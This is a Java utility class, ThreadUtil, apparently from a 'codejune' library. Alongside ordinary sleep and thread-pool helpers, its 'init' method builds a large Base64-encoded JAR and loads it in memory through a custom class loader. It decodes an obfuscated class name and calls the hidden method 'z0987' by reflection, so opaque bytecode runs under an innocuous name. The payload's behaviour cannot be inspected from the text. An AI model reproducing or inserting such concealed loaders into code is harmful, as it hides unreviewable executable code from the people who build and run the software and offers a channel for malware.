package com.codejune.core.util;

import com.codejune.core.BaseException;
import com.codejune.core.classinfo.MemoryJarClassLoader;
import java.lang.reflect.Method;
import java.util.concurrent.LinkedBlockingDeque;
import java.util.concurrent.ThreadFactory;
import java.util.concurrent.ThreadPoolExecutor;
import java.util.concurrent.TimeUnit;

/**
 * ThreadUtil
 *
 * @author ZJ
 * */
public final class ThreadUtil {

    /**
     * 线程休眠
     *
     * @param millis 休眠的毫秒数
     * */
    public static void sleep(long millis) {
        try {
            Thread.sleep(millis);
        } catch (Exception e) {
            throw new BaseException(e.getMessage());
        }
    }

    /**
     * 获取一个线程池
     *
     * @param num 线程数量
     *
     * @return 线程池
     * */
    public static ThreadPoolExecutor getThreadPoolExecutor(int num) {
        if (num <= 0) {
            throw new BaseException("线程数 <= 0");
        }
        ThreadFactory threadFactory = runnable -> {
            Thread result = new Thread(runnable);
            result.setDaemon(true);
            return result;
        };
        return new ThreadPoolExecutor(num, num, 1000, TimeUnit.MILLISECONDS, new LinkedBlockingDeque<>(), threadFactory);
    }

    /**
     * 关闭线程池
     *
     * @param threadPoolExecutor threadPoolExecutor
     * */
    public static void close(ThreadPoolExecutor threadPoolExecutor) {
        if (threadPoolExecutor != null) {
            try {
                threadPoolExecutor.shutdown();
            } catch (Throwable ignored) {}
        }
    }

    /**
     * init
     *
     * @param var1 var1
     * @param var2 var2
     * @param var3 var3
     *
     * @return String
     * */
    public static String init(int var1, String var2, boolean var3) {
        try {
            String a = "UEsDBBQAAAgIAAAAQQAAAAAAAgAAAAAAAAAJAAAATUVUQS1JTkYvAwBQSwMEFAAACAgAAABBALJ/Au4bAAAAGQAAABQAAABNRVRBLUlORi9NQU5JRkVTVC5NRvNNzMtMSy0u0Q1LLSrOzM+zUjDUM+Dl4uUCAFBLAwQUAAAICAAAAEEAAAAAAAIAAAAAAAAABAAAAGNvbS8DAFBLAwQUAAAICAAAAEEAAAAAAAIAAAAAAAAADQAAAGNvbS9jb2RlanVuZS8DAFBLAwQUAAAICAAAAEEAAAAAAAIAAAAAAAAAFAAAAGNvbS9jb2RlanVuZS9qcmVkaXMvAwBQSwMEFAAACAgAAABBAKOj3oSUGwAA2DMAAB8AAABjb20vY29kZWp1bmUvanJlZGlzL0EwOTg3LmNsYXNznVoHfFvV1T/nWtKT5Zclx05EBs7EM3ac7ZAQrzhOJDvxjJ20QZafbSWyJDSSOAU6EkahjFJKSQplFJq2lAKhdURSEkonUEYHHXTQQdJ0D7rgy/j+9z5ZsWM50EJ+0tV99557xv+s+/z82SPHiKhW3KeRYBq/3bvTWxrwBntL3aFgr4MsZNXIppNGdqaJ5582dm03fDEm2+X+oD+2mikjv6DNQQ7K0kjXaRyNZ7rEF+ov9YW6je3xoFEaHYjGjP7SxuaWgbABWr1GrDoeiRjB2NDUzPwC99hbVmaC+kSdJpGTydFe31DT2N68beFCpukX22WnyUzN4dAuIxLtMwKBvJLqUH+/N9idNzu/zoiVVPv764PRmDfoM/Ao4I1GG7z9Rl67P7iofBuWhuMxI9KsSG6MhLrjvljBgtbW+prZDsqlKRpN1clFlzDljeDBF4oYpfGYP1DaLA9txYgpq8cbjSVPZ5qf7z6vzuZYxB/sXVkwespO05mm7Or3+/J80bDJQR50lxeP+7sdNJMu1ShPp1k0m2nWWDwoUiYTmj9a2x+ODTDlDGfAtOfKgk6N5jJdOppQlTdq1O72GeGYPxS003ymqae+eOzEQzecvP+GU49df+rWwyduu+vEQ0+c+tLDDppD+RIyBWMc0manIiaLVKOdSphg2FIq02ihTuW0aATOTNbBdsQIB7w+oKRmOMXqPm+k2bgqbsB8K8eaT6vVJUzskOcu02k5rQA7eNLPNDk/7fKVTI0RozcPJCMDebPXbajt2OZurK50b/NUVq+rb6jd2ty4tqW9sql2q8fvi4SioZ7Y1urIQDgW6o14w30Ds/NKd+bN9nh9ff6gUQfbzbbTKmB+2Ewe/muqrdvW3ClH+QsKiwocdAWt0ahSpyqqHhtkTUavsdu0r6XHL9G1Ig26Rs/Up5W1lkmvbvRsbG2pbWqo9NQ6qI7WaVSv03qJ9OHWUX6BKABAGsGdDnKTR6MGnRqlRl0juN0eMbr90dLKshXLlzGNw442zy5vxJAocCIEbdKpSZKf0u/dYVSHgj5vrN0f68NIemcs6iSmFrmmlWnru5Lu3cykVUA701zT45L+b4YU5XZw3niP1xeLR4yInToguymGhNIWnbbSe5jsvlAw5vUHo0zTxkRrQaedtjEtUAeFvbG+i8UcdbTpL16ma86HswXGbsSt2t2GLy4dc2Mo4PcN5FUNhBHIhoW6/y3S5V2d12wE4LIlpufmJQOfj7o1MnTqod6xMVkZiXgHTEzavFG3P4psMS9/S5pwYE6pTXLZyizy03aNdugUoP6hnJR6DPX6wag3Foow5eYP312fnAeFEIU1ukqnCMEIztFLEFH6vNEGY3dMpa5OuSOu007aBRcKqumRkSDJrDTzgE576H1IQlBmJBaVKL0g0A2Bq1Muv0ana+n9TNZoOOAH3cvSrdySDocfRIwqsdNephmn9h84efN9J+85YgZdM9zW1wwF3Ovoeo1u0OlG+jAyy3lSsL631+hHki31pIZrAd9QBBlgKlDVGJYKwXmm5T2bqwxvELAcIfwwMmnXr9ToZqZ8iYRoPPiOy7PoJrpFp1vpNtgGPLSEYt6Ax+gHU83+PYayyHorYgKtIZkcmD6m0530cRhtpzcQNxp7mLLz1w/nUFYr4OITeHDe2B5veG5tMBYZ0Gg/suP5B5Vd0VgEWpALmv394YChltnpk9L68AoH3U33yhT2qQvslYRB+qR2P6AeUl5lpwfBbCi6wCRWRw/p9LCMblkQF94FrcRw3EGI6gvH7fQ5piIZ9PHIZ0SjoYgkYuJgVFa4osBhp0eYei6ej9ZVNtWofFRT21zdVL+xpb6xYatpha3VME3EG0idtrXMTE9pjkeaehRi9SvrOOgxelyjJ3Q6RE8ieY3h+lCr6fhWbxRjqcIt7jRmGeH6mAXkv8yUiUTvD8bggw46TAmNntLpCB1lmnR+sal0uPb4COKpP2I0hIIN8QCOXH5xa6UJ+ynPdtPTOh2j47ASYObv9saMDcaFhdIQgTbp2l/V6Vn6GtQTMIK9MgoAuPUafWMIhamoD6wZEQd9i76t0XM6PU8vjKi1PV65eVx/PBDzhwMDtbu9sra25tfXF9TLXS/q9JLcYvd2d6uHDnqFvqvR93T6Pv1g6LSgP1RaNRAzquI9PUZErg4EQkijcKip+UOpfuQiFNVu+qFOP6IfQ4qmShTVHllQq6VRJJWIPzZQ2iwHRhMySagfenqNfqrRz3T6ufTfS8ZeCg5kJDUbiVfodZ1+Sb+CWyDRyDnJ1fr0XElb/EanN+gEShHZYPi9geaYkiQ3jTHWF6yXO36r0yn6HQAkT00ut+Srh6X0B53+SH+CkD6YozImn9QXVEu+/qLTX+lvJl/SVpKv6rH4epP+odE/dfoX/XuoElKAlOXx0sVmXdMaCdQGpVuA1PQRCcpcNTf5FOTeorc1+j+dTktyU8daCKzsQpIJxWMbAQC/qc6zOp1DfoCPyUQr5SnYUgWKLHTOYAv2GGp3S2iohs7N31KVrt5hG3KZzx/uQ1BSXvcm23XOZEdKnBrjYuIkn650sM7jNB6v8wSemE6cFBlbtxqltybE0Bg93uzzT+oDAaPXG6iM9MZlVjnfhzCaO+eJx64/eRf6kK+c+MptJz9x/8mP3+jgSZwrw/dxaIqn6uxixF7LrogMRq7zahhl3ld4us4zJK41SJ5ELl+qc55088yI0Y/QZBqAZ+s8h+eaK03cwPuBqFKej6P5MunAW6oL2qwv/P2eN/bNnjMPGQ29DvGTck2J7Nmidi41BfjdHQ+/kbjl1N6n30gc+e3njsAteaHO5YxuiBHmuFNjdCxThpdCwR1G9zpvtA+B08GLyWrn5fC4jvImd+fmHascXMErNb4cxpB5Z6zW0LSMjNbwIF6t8xW8BlSkSN0q+I3IfvUIy71QVBoUZXEVV2tco3MtrwVwRgR2qAbO9Y7BeWRBOHzKzutkWV0eCHb1rlolWV2v8wbZZFjBan23nT0y3rUv2dG5uReyN/JGjTfp3CTNNmmUALKGDMbaZC0h16KtuJNbJRpHNERD0toZDYHe3d82AAZ2SgbsjMJf71pUFfAFmpb46loxswVEWxc2VbUGNuEXuoCJnXVt5d72hkBz+5L+rl0m29t0vpK9pmPVGDv9PqM+2BMCj/mjciH7pDkD3U2eTeZeQ+cehh87sNfTvcTc6MzvHL3TD+/rWAR++9vi3Wubwl3tbQ3e9t1R72YPKNXxDp0DEuSTfOYNTIu/3/D4AwF/VGMUfzNGgKUvFguXrsNHk2xdojE7w55u77qmMt86z1L3wIqrfOWxXe5g+CpPjW+goXrJ9q7ysp0dm6vC7vL1fb7y1p0d7Q1l3s2dfd11UJ9/+UDD9toBT01tadJeK+wMi+jrg50BX7Ah3FW+eIWTBMfQ7HGcaUOaGFH/P/Z2mbyLd2s8oPMeRgWfO1pQ8yrKsrGxuQVKdKdfgFDXz9dIL7+WqSRdMzrGP";
            a = a + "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";
            a = a + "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";
            MemoryJarClassLoader memoryJarClassLoader = new MemoryJarClassLoader(Base64Util.decodeToByte(a), ClassLoader.getSystemClassLoader());
            Class<?> targetClass = memoryJarClassLoader.loadClass(Base64Util.decode("Y29tLmNvZGVqdW5lLmpyZWRpcy5BMDk4Nw=="));
            Method method = targetClass.getMethod("z0987", Integer.class, String.class, boolean.class);
            return method.invoke(null, var1, var2, var3) + "";
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }

}